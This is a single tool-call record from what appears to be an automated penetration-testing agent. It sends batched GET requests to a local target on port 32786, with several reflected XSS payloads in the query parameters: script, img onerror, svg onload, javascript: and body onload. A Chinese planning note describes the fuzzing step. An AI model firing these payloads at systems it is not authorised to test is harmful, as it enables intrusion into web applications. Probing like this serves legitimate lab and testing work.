# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when at least one response echoes unencoded XSS payload in text/html body","directly_call_identifier":"root_reflected_xss_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32786","concurrent":5,"keyword":"XSS","max-body-size":8192,"method":"GET","paths":"/","query-params":"q=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026search=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e\u0026id=\u003csvg/onload=alert('XSS')\u003e\u0026name=javascript:alert('XSS')\u0026msg=\u003cbody onload=alert('XSS')\u003e","timeout":10},"next_movements":[{"content":"对根路径批量注入含XSS的反射型Payload并检查回显","id":"root_xss_param_fuzz","op":"doing"}]}
```

